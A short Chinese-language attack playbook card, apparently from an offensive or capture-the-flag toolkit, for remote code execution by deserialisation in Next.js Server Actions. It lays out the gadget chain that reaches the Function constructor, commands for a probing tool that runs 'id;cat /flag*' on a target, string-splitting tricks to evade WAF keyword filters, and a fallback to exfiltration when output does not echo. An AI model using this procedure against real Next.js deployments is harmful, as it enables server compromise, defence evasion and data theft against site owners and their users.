# CD-172 Next.js RSC / Server Action 反序列化 RCE
- **触发条件**
  - Next.js App Router（`_next/static`、`self.__next_f`）；`POST /` 带 `Next-Action` 就进 Flight；
  - 响应出现 `resolved_model`/`$@`/`$B`/thenable 关键字。
- **判据**
  - Flight 的 `$` 引用能沿属性链取值：`$1:constructor:constructor` == `Function`；
    `_response._prefix` 被当成**函数体**执行 → 等价 `new Function(prefix)()`。
  - 进异步分支要先被识别为 thenable：`then=$1:__proto__:then` + `_chunks=$Q2` + 字段 2 `[]`。
  - 回显靠 `throw new Error('PWN::'+out)`（框架把异常消息放进 500）；不回显就外带/写静态目录。
  - Action ID 必须来自目标自己的构建产物，每个部署不同。
- **命令**
  - `tools/webprobe/rsc.py discover --url http://h:3000`
  - `tools/webprobe/rsc.py exec --url http://h:3000 --action <id> --cmd 'id;cat /flag*'`
  - 只有 id 不确定时：`rsc.py payload --action <id> --cmd ...` 打印 curl
- **坑**
  - 字段必须是 `0/1/2`，multipart 边界别复用；
  - `_prefix` 里敏感标识符用字符串拼接拆开（绕简单关键字 WAF）；
  - 400 = 载荷结构错；404 = 路径/action id 错；500 无 PWN = 异常被吞/WAF。
- **预算**：discover 2 分钟；三次结构变体不中先确认 Next 版本与 action 入口。
